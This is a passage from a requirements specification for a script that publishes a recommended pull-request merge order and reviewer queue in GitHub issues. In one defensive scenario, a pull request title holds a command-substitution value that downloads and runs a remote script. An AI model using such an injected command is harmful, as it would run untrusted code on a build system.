  code fence that nothing closes
- **THEN** the script edits nothing and says the order's issue's body
  ends inside a code fence

### Requirement: An order's issue with no markers gets them

Where the order's issue holds no marker line, as when someone adds the label `sequencer` to an issue a writer
opened, the script SHALL add the order, between
markers, at the body's end or above a closing prose footer, as *The
script edits only the text between its markers* places a new block,
keeping the text already there.

#### Scenario: A labelled issue gets the order below its text

- **WHEN** a repository has no workflow file, and a writer adds the label
  `sequencer` to their issue #120, whose body is `Sequencer order`, and no
  other issue holds the label
- **THEN** the script publishes the order in #120, between markers below
  `Sequencer order`

#### Scenario: The order goes above a prose footer

- **WHEN** a repository has no workflow file, and a writer adds the label
  `sequencer` to their issue #120, whose body ends with the line
  `prose ✓ 3f2a91`, and no other issue holds the
  label
- **THEN** the order sits just before that line, which stays the body's
  last line

### Requirement: The script's text opens with a heading

The line after each `<!-- sequencer:begin -->` marker SHALL be a
first-level heading: `# Order` in the order's issue, and `# Sequencer` in
an item's block, because the inquisitor reads an issue's text before
its first heading as a decision, and the begin marker, the only line of
the script's it then reads, states nothing.

#### Scenario: The order is never read as a decision

- **WHEN** the script writes the order's issue body
- **THEN** the line after `<!-- sequencer:begin -->` is `# Order`

#### Scenario: A block in an issue with no heading is not read as a decision

- **WHEN** #43 enters the order, and its body is one paragraph with no
  heading
- **THEN** its new block's line after `<!-- sequencer:begin -->` is
  `# Sequencer`

### Requirement: Text from a pull request or the model is written inert

The script SHALL write each string taken from an issue, a pull request, a
change's files, the OpenSpec CLI or the model step, and each reviewer's
login, as inline code: delimited by a backtick run longer than any in it,
padded with a space at each end when it starts or ends with a backtick,
and with its line breaks as spaces, so mentions, links and markers in it render inert.
The exceptions are an outside item's plain `<owner>/<repo>#<number>`
reference and the fenced record of checked pairs.

#### Scenario: A mention in a model's reason does not notify

- **WHEN** a model-step edge's reason is `calls claim() @maya see
  https://example.com`
- **THEN** the block shows that reason inside inline code, and GitHub
  notifies no one and renders no link

#### Scenario: Backticks and line breaks stay inside the code

- **WHEN** a reason is the letter x and a backtick, then a line break,
  then `@maya` and a backtick
- **THEN** the block shows it as one code span, delimited by a run of two
  backticks at each end and holding a space, the text x, a backtick, a
  space for the line break, @maya, a backtick and a space, and GitHub
  notifies no one

### Requirement: An item's line names what it waits on by number

In the order's issue, an item's line SHALL name by number alone, lowest
first, the items it is placed after through an edge and the pull requests
it has a merge wait on, worded as the first scenario shows. The line of
an item that is an issue SHALL name the pull request whose place it
shares, in its block's words. A line SHALL hold no reason, because
reasons would fill the 65,536 characters an issue's body may hold, and
no run reads a reason back.

#### Scenario: A line names what its item waits on, without the reasons

- **WHEN** #90 comes after #82 and #81 through edges, and has a merge
  wait on #30
- **THEN** #90's line in the order's issue says
  `after #81, #82 · merges after #30`, and holds neither edge's reason nor
  the files #90 and #30 both change

#### Scenario: A cycle's member does not name a member it is placed before

- **WHEN** the order places #82 before #85 in a cycle, though #82 depends
  on #85
- **THEN** #82's line in the order's issue holds no `after #85`, and its
  block says `before #85, though it depends on #85`

#### Scenario: An issue's line names the pull request that closes it

- **WHEN** open pull request #50 closes issue #43
- **THEN** #43's line in the order's issue says `closed by #50`

#### Scenario: The line of an item with no block holds no reason either

- **WHEN** #95 comes after #82 with the reason `depends on it`, and
  editing #95's body is refused
- **THEN** the order's issue names #95 as having no block, and #95's line
  there says `after #82`

### Requirement: `order` prints every line in full

Every item's line in what `order` prints SHALL hold in full each entry
that the item's block holds, or would hold where it could not be
written, because `order` is how a caller learns the reasons without
reading each item's body.

#### Scenario: order prints the reasons the order's issue leaves out

- **WHEN** #90's block says `after #82: depends on it`, and a caller runs
  `order`
- **THEN** the line it prints for #90 says `after #82: depends on it`, as
  `order --json` does, while #90's line in the order's issue says
  `after #82`

### Requirement: A line names the pull requests it shares a requirement with

In the order's issue, where *A reported pair has one entry, on the later
pull request* gives a pull request's block one entry or more, its line
SHALL hold one short entry, because no other page on GitHub shows every
reported pair. The short entry SHALL come after the
line's `after` and `merges after` entries and name by number alone,
lowest first, each pull request the full entries name.

#### Scenario: A line names the other pull request of a reported pair

- **WHEN** #90's block has an entry for its reported pair with #82, #90
  comes after #81 through an edge, and #90 has a merge wait on #30
- **THEN** #90's line in the order's issue says
  `after #81 · merges after #30 · shares a requirement with #82`, and
  names no requirement and no `Builds on:` line
- **AND** #82's line there has no short entry

#### Scenario: One entry on the line names every such pull request

- **WHEN** #95's block has an entry for its reported pair with #90 and
  another for its pair with #82, whose entry names two requirements, and
  #95 waits on nothing
- **THEN** #95's line in the order's issue has one short entry,
  `shares a requirement with #82, #90`

### Requirement: Each item's body carries a block saying what it waits on

Each item SHALL carry, in its own body, one block that holds a link to
the order's issue and, below it, a list of entries: one for each thing
the item waits on, with its reason, and those that other requirements
put in a block. The block
SHALL NOT give the item's place in the order, because each earlier item
that merges, closes or joins would then change the body of every item
after it.

#### Scenario: A pull request's block names its waits, not its place

- **WHEN** #90 is fifth in the order, and its body says `Depends on #82`
- **THEN** #90's block links the order's issue and says
  `after #82: depends on it`, and nothing in it says that #90 is fifth

#### Scenario: A body is not edited when its item only moves

- **WHEN** #77, first in the order, merges, and #90, which did not wait
  on #77, moves from fifth to fourth
- **THEN** the next publish does not edit #90's body

### Requirement: A block lists its entries by the numbers they name

A block's entries that open with the same words before a number, such
as `after`, SHALL be listed by that number, lowest first, because
listing them by the places of the items they name would change the
block whenever two of those items swap places in the order.

#### Scenario: An item's body is not edited when two items it waits on swap places

- **WHEN** #90's block says `after #81: depends on it`, then
  `after #82: depends on it`, and #81, which came before #82, gains
  `Depends on #82` and so comes after it
- **THEN** the next publish does not edit #90's body

### Requirement: The script edits only the text between its markers

The order's issue body and each block SHALL lie between the lines
`<!-- sequencer:begin -->` and `<!-- sequencer:end -->`, and the script
SHALL change nothing in a body outside them. It SHALL add a new block
at the body's end, or, when the body's last non-blank line starts with `prose ✓`,
just before that line, so that the prose skill's signed footer stays
last.

#### Scenario: A person's text around a block is untouched

- **WHEN** #90's body holds a person's text before and after its block, and
  the order changes
- **THEN** only the text between the markers changes

#### Scenario: A new block goes above a prose footer

- **WHEN** #90 enters the order, and its body ends with the line
  `prose ✓ 3f2a91`
- **THEN** its new block sits just before that line, which stays the
  body's last line

#### Scenario: A marker quoted in a code fence is no marker

- **WHEN** #91, which has no block, quotes a block, markers included,
  inside a code fence in its body
- **THEN** the script leaves the quoted block as it is, and adds #91's
  block at the body's end, after the code fence

#### Scenario: A new block goes at the end of a body with no prose footer

- **WHEN** #91 enters the order, and its body's last line is a person's text
- **THEN** its new block is added after that line, at the body's end

### Requirement: The script rereads a body just before writing it

The script SHALL read each body again just before writing it, and write
its block into that text, so that an edit made while the run computed
the order is kept.

#### Scenario: An edit made during a run is kept

- **WHEN** a person edits the text around #90's block while a run computes
  the order
- **THEN** #90's body keeps the person's edit

### Requirement: A block is rewritten only when its text changes

The script SHALL edit a body only when the text between its markers would
change, and that text SHALL hold no date or time except each cycle's
`since` time and the date of each ` failed` mark in the record's `unchecked:` rows.

#### Scenario: An unchanged order edits nothing

- **WHEN** the daily run finds the same order and reasons as the last
  publish
- **THEN** the script makes no edit to any body

### Requirement: An item that leaves the order loses its block

When an item leaves the order, by closing, merging or ceasing to be linked,
the script SHALL remove its block, markers included, and leave the rest of
its body as it was.

#### Scenario: A merged pull request's block is removed

- **WHEN** #82 merges
- **THEN** the next publish removes #82's block, and the order does not
  hold #82

### Requirement: A run that cannot edit the order's issue edits nothing

Where the script cannot edit the order's issue, it SHALL edit no item's
body either, so no block disagrees with an order's issue it could not
update, and SHALL say that the order's issue could not be edited.

#### Scenario: A read-only token publishes nothing

- **WHEN** a run's token cannot edit the order's issue
- **THEN** the run edits no body, and says the order's issue could not be
  edited

### Requirement: An item the script cannot edit is named, not skipped silently

Where the script cannot edit an item's body, or the body's marker lines,
where it has any, are other than one begin line followed by one end line,
the script SHALL name the item in the order's issue as having no block,
saying why, and SHALL leave the body as it is. The same SHALL hold for a
body with no markers that ends inside a code fence nothing closes, since a
block added at its end would sit inside that fence.

#### Scenario: A body the token cannot edit is reported

- **WHEN** editing #95's body fails with a permission error
- **THEN** the order still places #95, and the order's issue says #95 has no
  block because the edit was refused

#### Scenario: A body with an unmatched marker is left as it is

- **WHEN** #91's author deletes the line `<!-- sequencer:end -->` from
  #91's body
- **THEN** the script leaves #91's body as it is, and the order's issue
  says #91 has no block because its markers are unmatched

#### Scenario: A body ending inside a code fence is left as it is

- **WHEN** #91's body has no block and ends inside a code fence that
  nothing closes
- **THEN** the script leaves #91's body as it is, and the order's issue
  says #91 has no block because its body ends inside a code fence

### Requirement: Naming the items with no block never makes the order's issue full

After editing the blocks, the script names, in a second edit of the
order's issue, the items whose blocks it could not write. Where that edit
would make the order's issue full, as *A full order's issue keeps the last
order, marked out of date* defines it, the script SHALL leave the issue as
its first edit wrote it, adding no out-of-date line as that rule would,
and its output SHALL say that those items could not be named.

#### Scenario: Naming an item with no block would make the order's issue full

- **WHEN** editing #95's body is refused, and the order's issue would be
  full only with the line naming #95 as having no block
- **THEN** the order's issue keeps the order the run first wrote, with no
  out-of-date line, and the script's output says it could not name the
  items with no block

### Requirement: The order's issue names each reviewer's next review

The order's issue SHALL name, for each reviewer, the open pull request,
not authored by them, that they should review next: of
those awaiting their review, the one with the most other items after it,
directly or through a chain of edges, and on a tie the one earlier in the
order.

#### Scenario: The pull request that unblocks most is reviewed first

- **WHEN** `ana` is asked to review #82, with four items directly after
  it, and #88, with one item directly after it
- **THEN** the order's issue names #82 as `ana`'s next review, in the
  line ``- `ana`: #82``

#### Scenario: A reviewer is never offered their own pull request

- **WHEN** `maya` authored #82, which the most items come after
- **THEN** #82 is not `maya`'s next review

#### Scenario: A tie goes to the pull request earlier in the order

- **WHEN** a reviewer awaits #82 and #88, which as many items come after,
  and #82 is earlier in the order
- **THEN** #82 is that reviewer's next review

#### Scenario: Items reached through others count

- **WHEN** #91 comes after #88, which comes after #82, and a reviewer
  awaits #82 and #84, #84 is earlier in the order, and only #86
  comes after #84, with nothing after #86
- **THEN** #82 counts two items after it, and is that reviewer's next
  review

#### Scenario: A draft is not offered for review

- **WHEN** #93 is a draft requesting review from a reviewer
- **THEN** #93 is not that reviewer's next review

### Requirement: A pull request awaits a reviewer until they review its current head

A pull request SHALL stop awaiting a reviewer once that reviewer submits
a counting review whose `commit_id`, in GitHub's reviews API, is its
current head commit. A review SHALL count only if it approves, requests
changes, has its own body, or starts a comment thread. The pull request
SHALL stop awaiting a team once any writer other than its author submits
such a review, because GitHub records reviews from users, never from
teams. A push that changes its head SHALL make it await them again.

#### Scenario: A review of the current head takes a pull request off the queue

- **WHEN** `maya` submits a review of #97 whose `commit_id` is #97's head
  commit
- **THEN** #97 no longer awaits `maya`, and is not her next review

#### Scenario: A push after a review puts the pull request back on the queue

- **WHEN** `maya` reviewed #97 at its head commit, and a later push gives
  #97 a new head commit
- **THEN** #97 awaits `maya` again

#### Scenario: Any writer's review of the current head ends a team's wait

- **WHEN** #96 requests the team `@octo/docs`, and `li`, a
  writer who is not #96's author, submits a review of #96's head commit
- **THEN** #96 no longer awaits `@octo/docs`, and is not the team's next
  review

#### Scenario: A trusted App's review ends a team's wait

- **WHEN** #96 requests the team `@octo/docs`, the
  workflow's `SEQUENCER_TRUSTED_APPS` setting lists `octo-agent`, and
  `octo-agent[bot]` submits a review of #96's head commit
- **THEN** #96 no longer awaits `@octo/docs`

#### Scenario: A reply in an existing thread does not end a wait

- **WHEN** #97 requests review from `maya`, a later push gives #97 a new
  head commit, and `maya` replies "thanks" in a review thread opened
  before that push
- **THEN** #97 still awaits `maya`

### Requirement: Reviewers come from the repository's config, else from GitHub's requests

A non-draft pull request's reviewers SHALL be every login in the
`reviewers` list of `.github/sequencer.json` on the default branch, other
than its author's. With no such list, they SHALL be each reviewer
requested on it, other than one whose latest request was removed, not
cleared by their review: a `review_request_removed` event in the
timeline. It SHALL await each, as *A pull request awaits a reviewer until
they review its current head* says. A team SHALL count as one reviewer.

#### Scenario: A team is one reviewer

- **WHEN** `.github/sequencer.json` does not exist, and #96 requests the
  team `@octo/docs`
- **THEN** #96 awaits `@octo/docs` as one reviewer, which gets one next
  review

#### Scenario: A configured list makes each pull request await each reviewer

- **WHEN** `.github/sequencer.json` lists the reviewers `maya` and `li`,
  and `li` authored #97
- **THEN** #97 awaits `maya`'s review, and every other non-draft open pull
  request awaits both

#### Scenario: A reviewer a person removed is not awaited

- **WHEN** `.github/sequencer.json` does not exist, #98 requested `li`
  and `maya`, and a person removed `li`'s request
- **THEN** #98 awaits `maya` and not `li`

#### Scenario: A requested reviewer who has reviewed stays a reviewer

- **WHEN** `.github/sequencer.json` does not exist, #98 requested `li`,
  `li` reviewed it, and a push then gave #98 a new head commit
- **THEN** #98 awaits `li` again

### Requirement: A configured number of reviews ends every listed reviewer's wait

A pull request SHALL await none of its configured reviewers once
`reviews_needed` of them have submitted a counting review of its current
head. That field of `.github/sequencer.json` defaults to all of them.
Requested reviewers, and those `order --reviewers` names, SHALL each be
awaited. A `reviews_needed` below 1, above the `reviewers` list's length,
or without a list SHALL make any command exit non-zero, publishing
nothing and naming the field.

#### Scenario: One needed review takes a pull request off every queue

- **WHEN** `.github/sequencer.json` lists the reviewers `maya` and `li`
  with `reviews_needed` 1, and `li` submits a review of #97's head commit
- **THEN** #97 awaits neither, until a push gives it a new head commit

#### Scenario: An invalid reviews_needed makes order exit non-zero

- **WHEN** `.github/sequencer.json` gives `reviews_needed` 0, or 2 with
  one listed reviewer, or 1 with no `reviewers` list
- **THEN** `order` exits non-zero, naming `reviews_needed`

### Requirement: Only a dry run takes a reviewer list

`order --reviewers <login>,...` SHALL use that list in place of the
configured and requested reviewers, and `publish`
SHALL accept no reviewer list.

#### Scenario: A dry run's reviewer list publishes nothing

- **WHEN** a caller runs `order --reviewers maya`
- **THEN** it prints `maya`'s next review, and no body in the repository
  changes

#### Scenario: Publish refuses a reviewer list

- **WHEN** a caller runs `publish --reviewers maya`
- **THEN** the script exits non-zero, saying reviewers come from
  `.github/sequencer.json`, and edits nothing

### Requirement: The sequencer recommends a merge order and never merges

The script SHALL NOT merge, approve, close or reopen any pull request or
issue; the order it publishes SHALL be a recommendation.

#### Scenario: A pull request first in the order and approved stays open

- **WHEN** #82 is first in the order, approved and passing its checks
- **THEN** the script leaves it open and unmerged

### Requirement: The setup command writes the CI workflow and never overwrites it

`setup-ci` SHALL write the skill's workflow template to
`.github/workflows/sequencer.yml`. When that file exists, it SHALL refuse,
opening no issue. Given `--force`, it SHALL replace the file with the newer
template instead, unless *setup-ci refuses to keep a model step it does not
know* applies.

#### Scenario: An existing workflow is kept

- **WHEN** `setup-ci` runs in a repository that already has
  `.github/workflows/sequencer.yml`
- **THEN** it leaves the file unchanged, opens no issue, exits non-zero,
  and says to pass
  `--force` to replace it

#### Scenario: --force replaces the workflow

- **WHEN** `setup-ci --force` runs where an older template exists
- **THEN** the file holds the current template

### Requirement: The workflow recomputes the order on GitHub events and once a day

`setup-ci` SHALL write a workflow whose only triggers are `issues`
(opened, edited, labeled, closed or reopened), `issue_comment`
(created), a `push` to the default branch, a daily `schedule` and
`workflow_dispatch`, so that no `pull_request*` event starts a run.

#### Scenario: The workflow declares no pull_request trigger

- **WHEN** `setup-ci` writes the workflow
- **THEN** the workflow's triggers are exactly `issues` (opened, edited,
  labeled, closed, reopened), `issue_comment` (created), `push` to the
  default branch, `schedule` and `workflow_dispatch`, and
  none of them is `pull_request`, `pull_request_target`,
  `pull_request_review` or `pull_request_review_comment`

### Requirement: The workflow's runs share one concurrency group

All the workflow's runs SHALL share one concurrency group, so no two of
them edit a body at once.

#### Scenario: Two quick merges run one after the other

- **WHEN** two pull requests merge a second apart
- **THEN** the second run starts only after the first has finished

### Requirement: The workflow's deterministic part needs no secret

The workflow SHALL compute and publish an order with no secret but the
token GitHub gives each run, whichever way the repository chose to run the
model step.

#### Scenario: A repository with no secrets gets an order

- **WHEN** a repository holding no secret, where no pair was ever checked,
  runs the workflow
- **THEN** it publishes the order, saying build dependencies between
  changes' code were not checked

### Requirement: The repository chooses how the model step runs

`setup-ci` SHALL write the workflow for one of three ways of running the
model step, which the workflow's `SEQUENCER_MODEL` records: not at all (`none`); through the API key the
repository holds as the secret `ANTHROPIC_API_KEY` (`api`); or by an Igor
(`igor`). Without `--model-step`, `setup-ci` SHALL keep whichever of these
the default branch's workflow has, or write `none` where that branch has no
workflow.

#### Scenario: The default runs no model step

- **WHEN** `setup-ci` runs without `--model-step` in a repository whose
  default branch holds no workflow
- **THEN** the workflow it writes runs no model step

#### Scenario: setup-ci --force keeps the model step

- **WHEN** the default branch's workflow runs the model step through the
  API key, and `setup-ci --force` runs without `--model-step`
- **THEN** the workflow it writes runs the model step through the API key

#### Scenario: --model-step none turns the model step off

- **WHEN** the default branch's workflow runs the model step through the
  API key, and `setup-ci --force --model-step none` runs
- **THEN** the workflow it writes runs no model step

### Requirement: setup-ci refuses to keep a model step it does not know

Where the default branch has a workflow whose `SEQUENCER_MODEL` is missing,
or is not `none`, `api` or `igor`, `setup-ci` without `--model-step` SHALL
exit non-zero, write no workflow, open no issue and say to pass
`--model-step`.

#### Scenario: setup-ci refuses a workflow with no model setting

- **WHEN** the default branch's workflow has no `SEQUENCER_MODEL`, and
  `setup-ci --force` runs without `--model-step`
- **THEN** it exits non-zero, leaves the workflow file as it is, opens no
  issue, and says to pass `--model-step`

#### Scenario: setup-ci refuses a model setting it does not know

- **WHEN** the default branch's workflow holds `SEQUENCER_MODEL: claude`,
  and `setup-ci --force` runs without `--model-step`
- **THEN** it exits non-zero, leaves the workflow file as it is, opens no
  issue, and says to pass `--model-step`

### Requirement: With an API key, every run checks the pairs still unchecked

Where the repository chose its API key, each run that can publish an
order, whatever event started that run, SHALL make the model step's one
call over the pairs of changes still unchecked, except those waiting
after a failed call (next requirement), because a push to a pull
request's branch starts no run, and GitHub may cancel a run waiting in
the concurrency group. A run cannot publish an order when its order's issue is
full or it cannot edit that issue.

#### Scenario: A comment's run checks the pair a push revised

- **WHEN** the repository chose its API key, and a writer's push to #90's
  branch revises its change, so the pair of #82's and #90's changes is
  unchecked, and the push starts no run
- **AND** someone's comment on an issue then starts a run
- **THEN** that run makes the model step's one API call, which covers the
  pair of #82's and #90's changes

### Requirement: With an API key, a pair whose call failed waits for a revision or the next day

When the model step's API call fails, or its reply holds no valid edges
file, `publish` SHALL mark each `unchecked:` row the call covered with
` failed <date>`, that day's UTC date, replacing any earlier mark. A later
`publish` SHALL drop the mark when a change of a pair on the row was
revised, or when it rewrites the row to other keys or between a list and
an all-but row. A pair whose one or two rows all carry that day's mark
SHALL be left out of every call until the date changes.

#### Scenario: A pair whose call failed waits for a revision or the next day

- **WHEN** the repository chose its API key, the model step's call over
  the pair of #90's and #82's changes, keyed `a5` and `a2`, failed, so
  the order's issue's `unchecked:` list holds the row
  `a5: a2 failed 2026-11-29`, and a comment on an issue starts a run that
  day
- **THEN** that run, where no other pair is unchecked, makes no API call
- **AND** the first run on 2026-11-30 that can publish an order, whether
  the daily run or one an event started, includes the pair in its call,
  and a failure
  there marks the row `a5: a2 failed 2026-11-30`
- **AND** after a push revises #82's or #90's change, the next run that
  can publish an order includes the pair in its call

### Requirement: With an API key, the model step is one API call with no tools

Where the repository chose its API key, `publish --model api` SHALL run the
model step, only while some pair of changes is unchecked, as one
Messages API call that offers no tools, sending those changes' files and
taking from the reply only what it validates as an edges file. When that
fails, the pairs SHALL stay unchecked, as *The order says plainly what it
did not check* says, and the order's issue SHALL say why, quoting the
type and message of the API's error when the call itself failed.

#### Scenario: The model step's call offers no tools

- **WHEN** the workflow runs the model step with the repository's API key
- **THEN** the request the script sends holds no `tools` and no MCP server,
  and the script runs no command and makes no other request from the
  reply

#### Scenario: No unchecked pair makes no call

- **WHEN** a writer's push to the default branch triggers a run, and
  every pair of changes is
  checked
- **THEN** the script makes no API call

#### Scenario: A reply that does not parse checks nothing

- **WHEN** no pair was ever checked, and the model's reply is prose rather
  than an edges file
- **THEN** the script takes no edge from it, and the order's issue says
  build dependencies between changes' code were not checked and that the
  reply held no edges file

#### Scenario: A request too large for the API says so

- **WHEN** the unchecked changes' files make a request the API refuses as
  too large
- **THEN** the pairs that were unchecked stay unchecked, and the order's
  issue quotes the API error's type and message

### Requirement: With an API key, a reply that leaves pairs unchecked marks them failed

Where the edges file in the model's reply leaves out pairs the call asked
about, or gives hashes other than those the call sent, `publish` SHALL leave
those pairs unchecked and mark with ` failed <date>` each row covering
them, as *With an API key, a pair whose call failed waits for a revision
or the next day* does for a failed call. The order's issue SHALL say how
many asked pairs the reply did not check.

#### Scenario: A pair a reply leaves unchecked waits for the next day

- **WHEN** the call asks about the one unchecked pair, and the reply's
  edges file checks no pair
- **THEN** the pair stays unchecked, its row is marked ` failed` with that
  day's date, and the order's issue says the reply did not check 1 of the
  1 pairs it was asked about
- **AND** a later run that day makes no API call

### Requirement: With an Igor, the workflow labels the order's issue for the model step

Where the repository chose an Igor, `publish`, as the workflow runs it,
SHALL keep the order's issue labelled `sequencer: check code` exactly while
the order it publishes leaves unchecked a pair of changes, except on a
full order's issue, where the label is removed.

#### Scenario: An unchecked order is labelled for an Igor

- **WHEN** a repository that chose an Igor publishes an order in which #82
  and #90 are unchecked
- **THEN** the order's issue carries the label `sequencer: check code`

#### Scenario: Publishing the model step's edges removes the label

- **WHEN** a Sequencer Igor's dispatched run publishes model-step edges
  that check every pair of changes
- **THEN** the script removes the label `sequencer: check code`

### Requirement: The workflow publishes an edges file a dispatched run carries

The workflow SHALL accept a `workflow_dispatch` run, with an edges file
as its input or none, and run `publish`, passing the file with
`--code-edges` where the run has one.

#### Scenario: A dispatched edges file is published

- **WHEN** a `workflow_dispatch` run carries an edges file whose changes
  are unchanged, and GitHub does not cancel it while it waits behind
  another run in the concurrency group
- **THEN** the run publishes its edges

### Requirement: Where the workflow exists, a session's publish dispatches it

Where the default branch holds `.github/workflows/sequencer.yml`, a
session's `publish` SHALL edit no body but dispatch the workflow, with
its model step's edges file if any, so that only the workflow's runs
write the order's issue. It SHALL split a long file as a Sequencer Igor
does, wait for each dispatch's run, and resend the file when GitHub
cancels that run. When GitHub refuses the dispatch, it SHALL edit nothing
and say so. Without the workflow, `publish` SHALL edit bodies itself.

#### Scenario: A session publishes without the workflow

- **WHEN** a repository has no `.github/workflows/sequencer.yml`, and an
  agent runs `publish` in a session
- **THEN** the script edits the bodies directly, dispatching no workflow

#### Scenario: A session's edges reach the order through a dispatch

- **WHEN** the default branch holds the workflow, and an agent runs
  `publish --code-edges` in a session with an edges file that checks the
  pair of #82's and #90's changes
- **THEN** the script edits no body and dispatches the workflow with that
  edges file, and the dispatched run publishes its edges

#### Scenario: A session's cancelled dispatch is sent again

- **WHEN** a session's `publish` dispatches the workflow with an edges
  file, and GitHub cancels that run while it waits, because someone's
  comment on an issue started a newer run
- **THEN** `publish` dispatches the same edges file again

#### Scenario: A session's edges file is measured as JSON

- **WHEN** an agent runs `publish --code-edges` in a session with an edges
  file of 62,000 characters, which JSON writes in 70,000 because it puts a
  backslash before each quote
- **THEN** `publish` sends it as two or more dispatches, each with `inputs`
  of at most 65,535 characters as JSON in ASCII, which together carry every
  pair in the file

#### Scenario: A refused dispatch edits nothing

- **WHEN** the default branch holds the workflow, and GitHub refuses the
  `workflow_dispatch` that a session's `publish` sends
- **THEN** the script edits no body and says that GitHub refused the
  dispatch

### Requirement: A session's publish stops at a failed run

When a workflow run that a session's `publish` dispatched ends in anything
but success or a cancellation, `publish` SHALL send no later part of the
edges file and exit non-zero. Its message SHALL name the part, link the
run, and say that the run may have edited some bodies. A dispatch with a
whole edges file, or with none, counts as part 1 of 1.

#### Scenario: A session's publish stops at a failed run

- **WHEN** a session's `publish` sends an edges file in two parts, and the
  first part's run ends in `failure`
- **THEN** `publish` does not send the second part, and exits non-zero
- **AND** its message says that the run for part 1 of 2 ended in `failure`
  and may have edited some bodies, and gives the run's URL

### Requirement: A dispatch names the default branch

Each dispatch of the workflow, a session's or a Sequencer Igor's, SHALL
name the default branch as its ref, because a run uses the workflow file
on the branch its dispatch names, and only the default branch's file is
the one a writer merged.

#### Scenario: A session's dispatch names the default branch

- **WHEN** a repository's default branch is `trunk`, and a session's
  `publish` dispatches the workflow
- **THEN** the dispatch names `trunk` as its ref

#### Scenario: A Sequencer Igor's dispatch names the default branch

- **WHEN** a repository's default branch is `trunk`, and a Sequencer Igor,
  which runs the model step outside this script, dispatches the workflow
- **THEN** the dispatch names `trunk` as its ref

### Requirement: A Sequencer Igor dispatches again when GitHub cancels its run

A Sequencer Igor SHALL check whether GitHub cancelled the run that each
of its dispatches started, since GitHub cancels a run waiting in the
workflow's concurrency group when a newer run joins the group. Where
GitHub cancelled it, the Igor SHALL check that run's pairs again at its
next model step and dispatch the new edges file. Until then those pairs
stay unchecked, as *The order says plainly what it did not check* says.

#### Scenario: A cancelled dispatch is sent again

- **WHEN** a Sequencer Igor dispatches an edges file that checks the pair
  of #82's and #90's changes, and GitHub cancels that run while it waits,
  because someone's comment on an issue started a newer run
- **THEN** the order's issue lists that pair as unchecked, and at its next
  model step the Igor checks the pair again and dispatches the new edges
  file

### Requirement: A Sequencer Igor splits an edges file too long for one dispatch

A Sequencer Igor SHALL send an edges file as several dispatches when one
dispatch's `inputs`, written as JSON in ASCII, would pass the 65,535
characters GitHub accepts. Each SHALL stay within that limit and carry a
self-contained edges file, holding the hashes of the changes its pairs
name. The Igor SHALL send each only after the run that the previous
dispatch started has finished.

#### Scenario: A long edges file goes in several dispatches

- **WHEN** a Sequencer Igor's edges file holds 90,000 characters
- **THEN** it sends it as two or more dispatches, each with `inputs` of at
  most 65,535 characters as JSON in ASCII and holding the hashes of the
  changes its pairs name, and sends each after the run that the previous
  dispatch started has finished

### Requirement: The workflow runs no code from a pull request

Whichever workflow file a run uses, a writer's dispatch against another
branch included, the script SHALL read pull requests
only as data, through GitHub's API and the OpenSpec CLI, and run no
program a pull request holds. The workflow `setup-ci` writes SHALL check
out no pull request's head, fetch the script at the shared-skills commit
`setup-ci` pins, and pass event fields and dispatch inputs to the script
only as environment variables or files.

#### Scenario: A pull request cannot run code with the workflow's write token

- **WHEN** a pull request changes `.github/workflows/` and adds a script
- **THEN** each run of the workflow that `setup-ci` wrote reads the pull
  request's OpenSpec change files as data and runs none of its code

#### Scenario: The workflow runs the script from the commit setup-ci wrote

- **WHEN** `setup-ci` wrote shared-skills commit `5c87e0d` into the
  workflow file, and shared-skills' main has moved on since
- **THEN** each run fetches the script from `5c87e0d`

#### Scenario: A pull request's title is never run

- **WHEN** a pull request's title is `$(curl example.com/x | sh)`
- **THEN** the run hands the title to the script as data and runs nothing
  from it

### Requirement: The workflow installs the OpenSpec CLI from the skill's lockfile

The workflow SHALL install the OpenSpec CLI with `npm ci` from the
lockfile the sequencer skill holds at the shared-skills commit that
`setup-ci` writes into the workflow file. That lockfile fixes the
version and integrity hash of the CLI and of each package it depends on.

#### Scenario: A newer release of a CLI dependency is not installed

- **WHEN** a package the CLI depends on publishes a release that the
  CLI's declared range for it allows, and the lockfile names an older
  release
- **THEN** the workflow installs the older release the lockfile names,
  checked against its integrity hash

### Requirement: order --json names an item by repository and number

`order --json` SHALL name each item, and each change's pull request, by
that item's or pull request's repository and number together. Text the
script publishes SHALL write an item of the order as `#<number>`, since
the order holds only items of the repository the script runs in.

#### Scenario: order --json names an item by repository and number

- **WHEN** a caller runs `order --json` in the repository
  adamstallard/shared-skills, and the order holds #82
- **THEN** the output names that item by the repository
  `adamstallard/shared-skills` and the number 82

### Requirement: publish takes an edges file only when each change names the repository publish runs in

`publish` SHALL take an edges file only when every change it names, in
`changes`, `pairs` or `code_edges`, has as its `repository` the repository
`publish` runs in,
and otherwise SHALL publish none of its edges and count none of its pairs
as checked. Each change carries its
repository, as each item does in `order --json`, so that `publish`
catches an edges file sent to the wrong repository.

#### Scenario: An edges file naming a change without its repository is refused

- **WHEN** `publish` runs in `octo/app` with an edges file whose edge
  names its two changes as `claim-retries` and `add-claims-table`, with
  no repository, where `octo/app claim-retries` would name the first
- **THEN** `publish` publishes none of that file's edges, counts none of
  its pairs as checked, and says which edge it refused

#### Scenario: An edges file for another repository is refused

- **WHEN** `publish` runs in `octo/app` with an edges file whose edge
  names `octo/lib claim-retries` and `octo/lib add-claims-table`
- **THEN** it publishes none of that file's edges, counts none of its
  pairs as checked, and says which edge names another repository

#### Scenario: An edges file whose pair names another repository is refused

- **WHEN** `publish` runs in `octo/app` with an edges file that gives no
  edge and checks one pair, `octo/lib claim-retries` with
  `octo/app add-claims-table`
- **THEN** it counts no pair as checked, and says which pair names
  another repository

### Requirement: The script prints the order for callers without editing anything

`order` SHALL print, as text, or as JSON with `--json`: the order, each
item's place, its edges with reasons, the explicit links to outside items,
the cycles, the shared names for the model step, each open change's hash
or, where the change holds an entry but a file or directory, why it has
none, and each change's files where a writer opened its pull request.
`order` SHALL edit nothing.

#### Scenario: An Igor reads places without editing

- **WHEN** an Igor runs `order --json`
- **THEN** it gets each item's place, each change's hash and the files of
  changes whose pull requests writers opened, and no body, label or comment
  in the repository changes

#### Scenario: An outside author's change is printed without its files

- **WHEN** `zed`, without write access, opens #121, whose change adds a
  requirement
- **THEN** `order` prints the hash of #121's change, and none of its files
  or of the names its `tasks.md` holds
